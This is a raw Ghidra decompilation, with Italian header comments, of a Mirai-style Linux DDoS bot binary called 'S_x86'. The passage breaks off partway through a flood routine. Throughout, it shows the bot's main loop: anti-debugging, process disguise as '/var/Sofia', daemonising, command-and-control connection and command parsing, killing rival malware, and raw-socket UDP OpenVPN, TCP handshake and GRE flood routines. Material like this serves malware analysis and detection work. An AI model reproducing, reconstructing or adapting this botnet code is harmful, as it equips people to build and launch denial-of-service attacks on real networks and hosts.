/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_x86
 * Architettura: x86:LE:32:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 86 di 1191 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- __deregister_frame_info_bases.part.0.cold @ 080494c0 ----
void __deregister_frame_info_bases_part_0_cold(void)

{
  abort();
}

// ---- release_registered_frames @ 080495b0 ----
void release_registered_frames(void)

{
  btree_destroy();
  btree_destroy();
  in_shutdown = 1;
  return;
}

// ---- main @ 080495e1 ----
undefined4 main(int param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  undefined1 uVar2;
  int iVar3;
  undefined4 uVar4;
  size_t __n;
  __pid_t _Var5;
  uint uVar6;
  int *piVar7;
  ssize_t sVar8;
  int iVar9;
  fd_set *pfVar10;
  byte bVar11;
  int local_5e4;
  ushort local_5de;
  timeval local_5dc;
  socklen_t local_5d4;
  undefined1 local_5d0;
  undefined1 local_5cf;
  void *local_5cc;
  undefined1 local_5c8;
  undefined4 local_5c4;
  undefined1 local_5c0 [32];
  sigset_t local_5a0;
  fd_set local_520;
  fd_set local_4a0;
  sockaddr local_420 [64];
  undefined4 *local_18;
  
  puVar1 = param_2;
  iVar9 = param_1;
  bVar11 = 0;
  local_18 = &param_1;
  defend_binary();
  sigemptyset(&local_5a0);
  sigaddset(&local_5a0,2);
  sigprocmask(0,&local_5a0,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,anti_gdb_entry);
  LOCAL_ADDR = util_local_addr();
  srv_addr = 0x16000002;
  DAT_080f93a8 = 0xb6f0b73;
  table_init();
  resolve_func = resolve_cnc_addr;
  ensure_single_instance();
  iVar3 = util_zero(local_5c0,0x20);
  if ((iVar9 == 2) && (iVar3 = util_strlen(puVar1[1]), iVar3 < 0x20)) {
    util_strcpy(local_5c0,puVar1[1],iVar3,iVar3);
    uVar4 = util_strlen(puVar1[1]);
    iVar3 = util_zero(puVar1[1],uVar4);
  }
  util_strcpy(*puVar1,"/var/Sofia",iVar3,iVar3);
  prctl(0xf,"/var/Sofia");
  __n = util_strlen("Hello, World!");
  write(1,"Hello, World!",__n);
  write(1,&DAT_080bd3ea,1);
  signal(0x11,(__sighandler_t)0x1);
  _Var5 = fork();
  if (0 < _Var5) {
    return 0;
  }
  _Var5 = setsid();
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
  local_5e4 = 0;
LAB_08049791:
  while( true ) {
    do {
      pfVar10 = &local_520;
      for (iVar9 = 0x20; iVar9 != 0; iVar9 = iVar9 + -1) {
        pfVar10->fds_bits[0] = 0;
        pfVar10 = (fd_set *)((int)pfVar10 + ((uint)bVar11 * -2 + 1) * 4);
      }
      pfVar10 = &local_4a0;
      for (iVar9 = 0x20; iVar9 != 0; iVar9 = iVar9 + -1) {
        pfVar10->fds_bits[0] = 0;
        pfVar10 = (fd_set *)((int)pfVar10 + ((uint)bVar11 * -2 + 1) * 4);
      }
      if (fd_ctrl != -1) {
        local_520.fds_bits[fd_ctrl / 0x20] = 1 << ((byte)fd_ctrl & 0x1f);
      }
      if ((fd_serv == -1) && (fd_serv = socket(2,1,0), fd_serv != -1)) {
        uVar6 = fcntl(fd_serv,3,0,pfVar10);
        fcntl(fd_serv,4,uVar6 | 0x800);
        (*(code *)resolve_func)();
        pending_connection = '\x01';
        connect(fd_serv,(sockaddr *)&srv_addr,0x10);
      }
      uVar6 = 1 << ((byte)fd_serv & 0x1f);
      if (pending_connection == '\0') {
        local_520.fds_bits[fd_serv / 0x20] = local_520.fds_bits[fd_serv / 0x20] | uVar6;
      }
      else {
        *(uint *)(local_420[-8].sa_data + (fd_serv / 0x20) * 4 + -2) =
             *(uint *)(local_420[-8].sa_data + (fd_serv / 0x20) * 4 + -2) | uVar6;
      }
      local_5dc.tv_sec = 10;
      iVar9 = fd_serv;
      if (fd_serv < fd_ctrl) {
        iVar9 = fd_ctrl;
      }
      local_5dc.tv_usec = 0;
      iVar9 = select(iVar9 + 1,&local_520,&local_4a0,(fd_set *)0x0,&local_5dc);
    } while (iVar9 == -1);
    if (iVar9 == 0) {
      local_420[0]._0_4_ = local_420[0]._0_4_ & 0xffff0000;
      iVar9 = local_5e4 + 1;
      iVar3 = local_5e4 % 6;
      local_5e4 = iVar9;
      if (iVar3 == 0) {
        send(fd_serv,local_420,2,0x4000);
      }
    }
    if ((fd_ctrl != -1) && ((1 << ((byte)fd_ctrl & 0x1f) & local_520.fds_bits[fd_ctrl / 0x20]) != 0)
       ) {
      local_5d4 = 0x10;
      accept(fd_ctrl,local_420,&local_5d4);
      huawei_kill();
      nvr_scanner_kill();
      attack_kill_all();
      kill(-_Var5,9);
      exit(0);
    }
    if (pending_connection == '\0') goto LAB_08049a93;
    pending_connection = '\0';
    if ((1 << ((byte)fd_serv & 0x1f) & *(uint *)(local_420[-8].sa_data + (fd_serv / 0x20) * 4 + -2))
        == 0) break;
    local_420[0].sa_family = 4;
    local_420[0].sa_data[0] = '\0';
    local_420[0].sa_data[1] = '\0';
    local_5d4 = 0;
    getsockopt(fd_serv,1,4,&local_5d4,(socklen_t *)local_420);
    if (local_5d4 == 0) {
      uVar2 = util_strlen(local_5c0);
      local_5de = CONCAT11(local_5de._1_1_,uVar2);
      LOCAL_ADDR = util_local_addr();
      send(fd_serv,"",4,0x4000);
      send(fd_serv,&local_5de,1,0x4000);
      if ((byte)local_5de != 0) {
        send(fd_serv,local_5c0,(uint)(byte)local_5de,0x4000);
      }
    }
    else {
      close(fd_serv);
      fd_serv = -1;
      uVar6 = rand_next();
      sleep(uVar6 % 10 + 1);
    }
  }
  goto LAB_08049af4;
LAB_08049a93:
  if ((fd_serv == -1) || ((1 << ((byte)fd_serv & 0x1f) & local_520.fds_bits[fd_serv / 0x20]) == 0))
  goto LAB_08049791;
  piVar7 = __errno_location();
  *piVar7 = 0;
  sVar8 = recv(fd_serv,&local_5de,2,0x4002);
  if (sVar8 != -1) {
    if (sVar8 == 0) goto LAB_08049af4;
    if (local_5de == 0) {
      recv(fd_serv,&local_5de,2,0x4000);
      goto LAB_08049791;
    }
    local_5de = CONCAT11((char)local_5de,(char)(local_5de >> 8));
    if (0x400 < local_5de) {
      close(fd_serv);
      fd_serv = -1;
    }
    *piVar7 = 0;
    sVar8 = recv(fd_serv,local_420,(uint)local_5de,0x4002);
    if (sVar8 != -1) {
      if (sVar8 != 0) {
        recv(fd_serv,&local_5de,2,0x4000);
        local_5de = CONCAT11((char)local_5de,(char)(local_5de >> 8));
        if (1 < local_5de) {
          local_5de = local_5de - 2;
        }
        recv(fd_serv,local_420,(uint)local_5de,0x4000);
        iVar9 = attack_parse(local_420,local_5de,&local_5d4);
        if (iVar9 == 0) {
          attack_start(local_5d4,local_5d0,local_5cf,local_5cc,local_5c8,local_5c4,0,0);
          free(local_5cc);
        }
        goto LAB_08049791;
      }
      goto LAB_08049af4;
    }
  }
  if ((*piVar7 == 0xb) || (*piVar7 == 4)) goto LAB_08049791;
LAB_08049af4:
  teardown_connection();
  goto LAB_08049791;
}

// ---- deregister_tm_clones @ 08049cf0 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 08049d30 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 08049e05 ----
void __regparm3 add_attack(undefined1 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)calloc(1,8);
  *puVar1 = param_2;
  *(undefined1 *)(puVar1 + 1) = param_1;
  methods = realloc(methods,(uint)methods_len * 4 + 4);
  *(undefined4 **)((int)methods + (uint)methods_len * 4) = puVar1;
  methods_len = methods_len + 1;
  return;
}

// ---- attack_init @ 08049e6a ----
undefined4 attack_init(void)

{
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  add_attack();
  return 1;
}

// ---- attack_kill_all @ 08049f70 ----
void attack_kill_all(void)

{
  int *piVar1;
  int *piVar2;
  
  piVar1 = &attack_ongoing;
  do {
    if (*piVar1 != 0) {
      kill(*piVar1,9);
    }
    piVar2 = piVar1 + 1;
    *piVar1 = 0;
    piVar1 = piVar2;
  } while (piVar2 != &methods);
  return;
}

// ---- attack_start @ 08049faa ----
void attack_start(uint param_1,char param_2,undefined1 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  undefined4 *puVar1;
  int iVar2;
  __pid_t __pid;
  
  pid1 = fork();
  if ((pid1 == -1) || (0 < pid1)) {
    return;
  }
  pid2 = fork();
  if (pid2 != -1) {
    if (pid2 == 0) {
      sleep(param_1);
      __pid = getppid();
      kill(__pid,9);
    }
    else {
      for (iVar2 = 0; iVar2 < (int)(uint)methods_len; iVar2 = iVar2 + 1) {
        puVar1 = *(undefined4 **)(methods + iVar2 * 4);
        if (*(char *)(puVar1 + 1) == param_2) {
          (*(code *)*puVar1)(param_3,param_4,param_5,param_6);
          break;
        }
      }
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 0804a082 ----

undefined4 attack_get_opt_str(byte param_1,undefined4 *param_2,char param_3,undefined4 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (param_1 <= uVar1) {
      return param_4;
    }
    if (*(char *)(param_2 + 1) == param_3) break;
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  }
  return *param_2;
}

// ---- attack_get_opt_int @ 0804a0b3 ----
undefined4
attack_get_opt_int(undefined1 param_1,undefined4 param_2,undefined1 param_3,undefined4 param_4)

{
  undefined8 uVar1;
  
  uVar1 = attack_get_opt_str(param_1,param_2,param_3,0);
  if ((int)uVar1 != 0) {
    param_4 = __isoc23_strtol((int)uVar1,0,10,(int)((ulonglong)uVar1 >> 0x20));
  }
  return param_4;
}

// ---- attack_get_opt_ip @ 0804a0f9 ----
in_addr_t attack_get_opt_ip(undefined1 param_1,undefined4 param_2,undefined1 param_3,
                           in_addr_t param_4)

{
  char *__cp;
  
  __cp = (char *)attack_get_opt_str(param_1,param_2,param_3,0);
  if (__cp != (char *)0x0) {
    param_4 = inet_addr(__cp);
  }
  return param_4;
}

// ---- attack_parse @ 0804a183 ----
undefined4 attack_parse(uint *param_1,uint param_2,uint *param_3)

{
  undefined1 *puVar1;
  byte bVar2;
  undefined **ppuVar3;
  uint uVar4;
  undefined1 *puVar5;
  undefined2 *puVar6;
  undefined2 *puVar7;
  undefined2 *puVar8;
  void *pvVar9;
  undefined4 *puVar10;
  undefined1 *puVar11;
  undefined1 *puVar12;
  uint __nmemb;
  int iVar13;
  undefined1 *puVar14;
  undefined1 *puVar15;
  
  ppuVar3 = &_GLOBAL_OFFSET_TABLE_;
  if (3 < param_2) {
    uVar4 = *param_1;
    uVar4 = uVar4 >> 0x18 | (uVar4 & 0xff0000) >> 8 | (uVar4 & 0xff00) << 8 | uVar4 << 0x18;
    *param_3 = uVar4;
    if (param_2 != 4) {
      *(char *)(param_3 + 1) = (char)param_1[1];
      if (param_2 != 5) {
        bVar2 = *(byte *)((int)param_1 + 5);
        puVar5 = (undefined1 *)CONCAT31((int3)(uVar4 >> 8),bVar2);
        *(byte *)((int)param_3 + 5) = bVar2;
        if (bVar2 != 0) {
          __nmemb = (uint)bVar2;
          uVar4 = __nmemb * 5;
          if (uVar4 <= param_2 - 6) {
            puVar15 = puVar5;
            puVar6 = (undefined2 *)calloc(__nmemb,0x18);
            param_3[2] = (uint)puVar6;
            puVar7 = puVar6;
            puVar10 = (undefined4 *)((int)param_1 + 6);
            do {
              puVar14 = (undefined1 *)*puVar10;
              *puVar7 = 2;
              puVar8 = puVar7 + 0xc;
              *(undefined1 **)(puVar7 + 8) = puVar14;
              *(undefined1 *)(puVar7 + 10) = *(undefined1 *)(puVar10 + 1);
              *(undefined1 **)(puVar7 + 2) = puVar14;
              puVar7 = puVar8;
              puVar10 = (undefined4 *)((int)puVar10 + 5);
            } while (puVar8 != puVar6 + __nmemb * 0xc);
            iVar13 = (param_2 - 6) + __nmemb * -5;
            if (iVar13 != 0) {
              bVar2 = *(byte *)(uVar4 + (int)param_1 + 6);
              *(byte *)(param_3 + 3) = bVar2;
              if (bVar2 != 0) {
                puVar11 = (undefined1 *)((int)param_1 + uVar4 + 7);
                iVar13 = iVar13 + -1;
                puVar15 = puVar14;
                pvVar9 = calloc((uint)bVar2,8);
                param_3[4] = (uint)pvVar9;
                for (uVar4 = 0; uVar4 < (byte)param_3[3]; uVar4 = uVar4 + 1) {
                  puVar5 = puVar14;
                  if (iVar13 == 0) goto LAB_0804a2f1;
                  puVar10 = (undefined4 *)(param_3[4] + uVar4 * 8);
                  *(undefined1 *)(puVar10 + 1) = *puVar11;
                  if (iVar13 == 1) goto LAB_0804a2f1;
                  puVar12 = (undefined1 *)(uint)(byte)puVar11[1];
                  puVar1 = puVar11 + 2;
                  if ((undefined1 *)(iVar13 + -2) < puVar12) goto LAB_0804a2f1;
                  iVar13 = (iVar13 + -2) - (int)puVar12;
                  pvVar9 = calloc((size_t)(puVar12 + 1),1);
                  *puVar10 = pvVar9;
                  puVar14 = puVar12;
                  puVar15 = puVar11;
                  util_memcpy(pvVar9,puVar1);
                  puVar11 = puVar1 + (int)puVar12;
                }
              }
              return 0;
            }
LAB_0804a2f1:
            free((void *)param_3[2]);
            free_opts(param_3[4],(char)param_3[3],puVar5,puVar15,ppuVar3);
          }
        }
      }
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 0804a3e0 ----
void attack_udp_openvpn(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  short sVar2;
  undefined2 uVar3;
  void *pvVar4;
  int __fd;
  uint uVar5;
  int iVar6;
  byte *pbVar7;
  uint uVar8;
  char local_4a [14];
  sockaddr local_3c;
  sockaddr local_2c;
  undefined4 uStack_14;
  
  uStack_14 = 0x804a3e9;
  pvVar4 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_4a[1] = (char)sVar2;
  local_4a[0] = (char)((ushort)sVar2 >> 8);
  if (sVar2 == -1) {
    local_4a._0_2_ = rand_next();
  }
  iVar6 = 0;
  pbVar7 = (byte *)(param_2 + 0x14);
  uVar3._1_1_ = (char)uVar1;
  uVar3._0_1_ = (char)((ushort)uVar1 >> 8);
  while( true ) {
    if ((int)(param_1 & 0xff) <= iVar6) {
      do {
        for (uVar8 = 0; (param_1 & 0xff) != uVar8; uVar8 = uVar8 + 1) {
          send(*(int *)((int)pvVar4 + uVar8 * 4),openvpn,0x36,0x4000);
        }
      } while( true );
    }
    __fd = socket(2,2,0);
    *(int *)((int)pvVar4 + iVar6 * 4) = __fd;
    if (__fd == -1) break;
    local_3c.sa_family = 2;
    local_3c.sa_data[2] = '\0';
    local_3c.sa_data[3] = '\0';
    local_3c.sa_data[4] = '\0';
    local_3c.sa_data[5] = '\0';
    local_3c.sa_data[0] = local_4a[0];
    local_3c.sa_data[1] = local_4a[1];
    bind(__fd,&local_3c,0x10);
    local_2c.sa_family = 2;
    uVar8 = *(uint *)(pbVar7 + -4);
    local_2c.sa_data._0_2_ = uVar3;
    if (*pbVar7 < 0x20) {
      uVar5 = rand_next();
      uVar8 = (uVar8 >> 0x18 | (uVar8 & 0xff0000) >> 8 | (uVar8 & 0xff00) << 8 | uVar8 << 0x18) +
              (uVar5 >> (*pbVar7 & 0x1f));
      uVar8 = uVar8 >> 0x18 | (uVar8 & 0xff0000) >> 8 | (uVar8 & 0xff00) << 8 | uVar8 * 0x1000000;
    }
    iVar6 = iVar6 + 1;
    pbVar7 = pbVar7 + 0x18;
    local_2c.sa_data._2_4_ = uVar8;
    connect(__fd,&local_2c,0x10);
  }
  exit(1);
}

// ---- attack_handshake @ 0804a538 ----
void attack_handshake(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  void *__buf;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  char cVar11;
  short sVar12;
  short sVar13;
  short sVar14;
  undefined2 uVar15;
  void *pvVar16;
  void *pvVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  int iVar21;
  uint uVar22;
  time_t tVar23;
  uint *puVar24;
  undefined1 *puVar25;
  time_t tVar26;
  undefined4 uVar27;
  sockaddr *__addr;
  undefined4 extraout_ECX;
  undefined4 extraout_EDX;
  undefined4 extraout_EDX_00;
  undefined4 extraout_EDX_01;
  undefined4 uVar28;
  undefined4 extraout_EDX_02;
  undefined8 uVar29;
  undefined1 *local_194;
  int local_144 [2];
  sockaddr local_13c;
  sockaddr local_12c;
  undefined1 local_11c [20];
  short local_108;
  byte local_fb;
  
  pvVar16 = calloc(param_1 & 0xff,0x10);
  pvVar17 = calloc(param_1 & 0xff,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  sVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  sVar13 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar5 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar11 = attack_get_opt_int(param_3,param_4,1,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_144[0] = 1;
  iVar19 = setsockopt(__fd,0,3,local_144,4);
  if (iVar19 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_144[0] = 0;
  uVar27 = extraout_EDX;
  do {
    if ((int)(param_1 & 0xff) <= local_144[0]) {
      do {
        for (local_144[0] = 0; uVar29 = CONCAT44(uVar27,local_144[0]),
            local_144[0] < (int)(param_1 & 0xff); local_144[0] = local_144[0] + 1) {
          __buf = *(void **)((int)pvVar17 + local_144[0] * 4);
          if (sVar12 == -1) {
            uVar29 = rand_next();
            *(short *)((int)__buf + 4) = (short)uVar29;
          }
          uVar28 = (undefined4)((ulonglong)uVar29 >> 0x20);
          uVar27 = (undefined4)uVar29;
          if (cVar11 != '\0') {
            uVar27 = rand_str((int)__buf + 0x28,iVar18,uVar28,uVar28);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14,uVar27,uVar27);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar15;
          iVar19 = *(int *)((int)pvVar16 + local_144[0] * 0x10 + 4);
          *(int *)((int)pvVar16 + local_144[0] * 0x10 + 4) = iVar19 + 1;
          uVar15 = *(undefined2 *)((int)pvVar16 + local_144[0] * 0x10 + 8);
          *(uint *)((int)__buf + 0x18) = (uint)CONCAT11((char)iVar19,(char)((uint)iVar19 >> 8));
          *(uint *)((int)__buf + 0x1c) = (uint)CONCAT11((char)uVar15,(char)((ushort)uVar15 >> 8));
          uVar15 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   CONCAT11((char)(iVar18 + 0x14),(char)((uint)(iVar18 + 0x14) >> 8)
                                           ),iVar18 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)(local_144[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
          uVar27 = extraout_EDX_02;
        }
      } while( true );
    }
    while( true ) {
      iVar19 = socket(2,1,0);
      uVar27 = extraout_EDX_00;
      if (iVar19 == -1) break;
      uVar20 = fcntl(iVar19,3,0,iVar19);
      fcntl(iVar19,4,uVar20 | 0x800);
      iVar21 = local_144[0] * 0x18 + param_2;
      local_13c.sa_family = 2;
      uVar20 = *(uint *)(iVar21 + 0x10);
      if (*(byte *)(iVar21 + 0x14) < 0x20) {
        uVar22 = rand_next();
        uVar20 = (uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                 uVar20 << 0x18) +
                 (uVar22 >> (*(byte *)(param_2 + 0x14 + local_144[0] * 0x18) & 0x1f));
        uVar20 = uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                 uVar20 * 0x1000000;
      }
      sVar14 = CONCAT11((char)sVar13,(char)((ushort)sVar13 >> 8));
      local_13c.sa_data._2_4_ = uVar20;
      if (sVar13 == -1) {
        sVar14 = rand_next();
      }
      local_13c.sa_data._0_2_ = sVar14;
      connect(iVar19,&local_13c,0x10);
      tVar23 = time((time_t *)0x0);
      do {
        local_144[1] = 0x10;
        uVar20 = recvfrom(__fd,local_11c,0x100,0x4000,&local_12c,(socklen_t *)(local_144 + 1));
        uVar27 = local_13c.sa_data._2_4_;
        uVar15 = local_13c.sa_data._0_2_;
        iVar21 = local_144[0];
        if (uVar20 == 0xffffffff) {
          return;
        }
        if ((local_12c.sa_data._2_4_ == local_13c.sa_data._2_4_) && (0x28 < uVar20)) {
          if (local_108 == local_13c.sa_data._0_2_) {
            if ((~local_fb & 0x12) == 0) {
              puVar24 = (uint *)(local_144[0] * 0x10 + (int)pvVar16);
              *puVar24 = local_13c.sa_data._2_4_;
              *(undefined2 *)((int)puVar24 + 0xe) = local_13c.sa_data._0_2_;
              uVar20 = *(uint *)(local_194 + 4);
              uVar22 = *(uint *)(local_194 + 8);
              uVar1 = *(undefined2 *)(local_194 + 2);
              uVar20 = uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                       uVar20 << 0x18;
              uVar22 = uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                       uVar22 << 0x18;
              puVar24[1] = uVar20;
              *(undefined2 *)(puVar24 + 3) = uVar1;
              puVar24[2] = uVar22;
              puVar25 = (undefined1 *)malloc(iVar18 + 0x28);
              *puVar25 = 0x45;
              *(undefined1 **)((int)pvVar17 + iVar21 * 4) = puVar25;
              local_194 = puVar25 + 0x14;
              puVar25[1] = uVar2;
              *(ushort *)(puVar25 + 2) =
                   CONCAT11((char)(iVar18 + 0x28),(char)((uint)(iVar18 + 0x28) >> 8));
              *(ushort *)(puVar25 + 4) = CONCAT11((char)sVar12,(char)((ushort)sVar12 >> 8));
              puVar25[8] = uVar3;
              if (cVar4 != '\0') {
                *(undefined2 *)(puVar25 + 6) = 0x40;
              }
              *(undefined4 *)(puVar25 + 0x10) = uVar27;
              *(uint *)(puVar25 + 0x1c) = uVar20;
              puVar25[9] = 6;
              *(undefined2 *)(puVar25 + 0x16) = uVar15;
              uVar27 = LOCAL_ADDR;
              *(uint *)(puVar25 + 0x18) = uVar22;
              *(undefined4 *)(puVar25 + 0xc) = uVar27;
              *(undefined2 *)(puVar25 + 0x14) = uVar1;
              *(ushort *)(puVar25 + 0x20) =
                   (ushort)*(undefined4 *)(puVar25 + 0x20) & 0xee0f | 0x1180;
              uVar15 = rand_next();
              *(undefined2 *)(puVar25 + 0x22) = uVar15;
              puVar25[0x21] =
                   (bVar9 & 1) * '\x02' | bVar10 & 1 | (bVar8 & 1) << 2 | (bVar7 & 1) << 3 |
                   (bVar6 & 1) << 4 | (bVar5 & 1) << 5 | puVar25[0x21] & 0xc0;
              rand_str(puVar25 + 0x28,iVar18,extraout_ECX,extraout_ECX);
              uVar27 = extraout_EDX_01;
              goto LAB_0804aa2b;
            }
            if ((local_fb & 5) != 0) break;
          }
        }
        tVar26 = time((time_t *)0x0);
      } while (tVar26 - tVar23 < 0xb);
      close(iVar19);
    }
LAB_0804aa2b:
    local_144[0] = local_144[0] + 1;
  } while( true );
}

// ---- attack_gre_ip @ 0804ab52 ----
void attack_gre_ip(uint param_1,int param_2,undefined1 param_3,undefined4 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  short sVar6;
  short sVar7;
  undefined2 uVar8;
  void *pvVar9;
  uint uVar10;
  undefined4 uVar11;
  int iVar12;
  int iVar13;
  int __fd;
  int iVar14;
  undefined1 *puVar15;
  int iVar16;
  uint uVar17;
  undefined4 uVar18;
  sockaddr *__addr;
  uint uVar19;
  uint local_20 [3];
  undefined4 uStack_14;
  
  uStack_14 = 0x804ab5b;
  pvVar9 = calloc(param_1 & 0xff,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar12 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  cVar5 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar13 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_20[0] = 1;
    iVar14 = setsockopt(__fd,0,3,local_20,4);
    if (iVar14 != -1) {
      uVar19 = 0;
      while( true ) {
        if ((int)(param_1 & 0xff) <= (int)uVar19) break;
        local_20[0] = uVar19;
        puVar15 = (undefined1 *)calloc(0x5e6,4);
        *puVar15 = 0x45;
        *(undefined1 **)((int)pvVar9 + uVar19 * 4) = puVar15;
        puVar15[1] = uVar1;
        *(ushort *)(puVar15 + 2) =
             CONCAT11((char)(iVar12 + 0x34),(char)((uint)(iVar12 + 0x34) >> 8));
        *(ushort *)(puVar15 + 4) = CONCAT11((char)uVar10,(char)(uVar10 >> 8));
        puVar15[8] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar15 + 6) = 0x40;
        }
        puVar15[9] = 0x2f;
        *(undefined2 *)(puVar15 + 0x16) = 8;
        *(int *)(puVar15 + 0xc) = iVar13;
        puVar15[0x18] = 0x45;
        *(undefined4 *)(puVar15 + 0x10) = *(undefined4 *)(param_2 + 0x10 + uVar19 * 0x18);
        puVar15[0x19] = uVar1;
        *(ushort *)(puVar15 + 0x1a) =
             CONCAT11((char)(iVar12 + 0x1c),(char)((uint)(iVar12 + 0x1c) >> 8));
        *(ushort *)(puVar15 + 0x1c) =
             CONCAT11((char)~(uVar10 & 0xffff),(char)(~(uVar10 & 0xffff) >> 8));
        puVar15[0x20] = uVar2;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar15 + 0x1e) = 0x40;
        }
        puVar15[0x21] = 0x11;
        iVar14 = rand_next();
        *(int *)(puVar15 + 0x24) = iVar14;
        if (cVar5 == '\0') {
          iVar14 = 0x3ff - iVar14;
        }
        else {
          iVar14 = *(int *)(puVar15 + 0x10);
        }
        *(int *)(puVar15 + 0x28) = iVar14;
        *(ushort *)(puVar15 + 0x2c) = CONCAT11((char)uVar11,(char)((uint)uVar11 >> 8));
        *(ushort *)(puVar15 + 0x2e) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar15 + 0x30) = CONCAT11((char)(iVar12 + 8),(char)((uint)(iVar12 + 8) >> 8));
        uVar19 = local_20[0] + 1;
      }
      do {
        for (local_20[0] = 0; (int)local_20[0] < (int)(param_1 & 0xff);
            local_20[0] = local_20[0] + 1) {
          __buf = *(void **)((int)pvVar9 + local_20[0] * 4);
          iVar16 = local_20[0] * 0x18 + param_2;
          iVar14 = (int)__buf + 0x18;
          if (*(byte *)(iVar16 + 0x14) < 0x20) {
            uVar19 = *(uint *)(iVar16 + 0x10);
            uVar17 = rand_next(iVar12,iVar14);
            uVar19 = uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                     uVar19 << 0x18;
            uVar17 = (uVar17 >> (*(byte *)(param_2 + 0x14 + local_20[0] * 0x18) & 0x1f)) + uVar19;
            *(uint *)((int)__buf + 0x10) =
                 uVar17 >> 0x18 | (uVar17 & 0xff0000) >> 8 | (uVar17 & 0xff00) << 8 |
                 uVar17 * 0x1000000;
          }
          if (iVar13 == -1) {
            uVar18 = rand_next(iVar12,iVar14);
            *(undefined4 *)((int)__buf + 0xc) = uVar18;
          }
          if ((short)uVar10 == -1) {
            sVar7 = rand_next(iVar12,iVar14);
            *(short *)((int)__buf + 4) = sVar7;
            *(short *)((int)__buf + 0x1c) = 999 - sVar7;
          }
          if ((short)uVar11 == -1) {
            uVar8 = rand_next(iVar12,iVar14);
            *(undefined2 *)((int)__buf + 0x2c) = uVar8;
          }
          if (sVar6 == -1) {
            uVar8 = rand_next(iVar12,iVar14);
            *(undefined2 *)((int)__buf + 0x2e) = uVar8;
          }
          if (cVar5 == '\0') {
            uVar18 = rand_next();
          }
          else {
            uVar18 = *(undefined4 *)((int)__buf + 0x10);
          }
          *(undefined4 *)((int)__buf + 0x28) = uVar18;
          if (cVar4 != '\0') {
            uVar18 = rand_str((int)__buf + 0x34,iVar12,uVar19,uVar19);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar8 = checksum_generic(__buf,0x14,uVar18,uVar18);
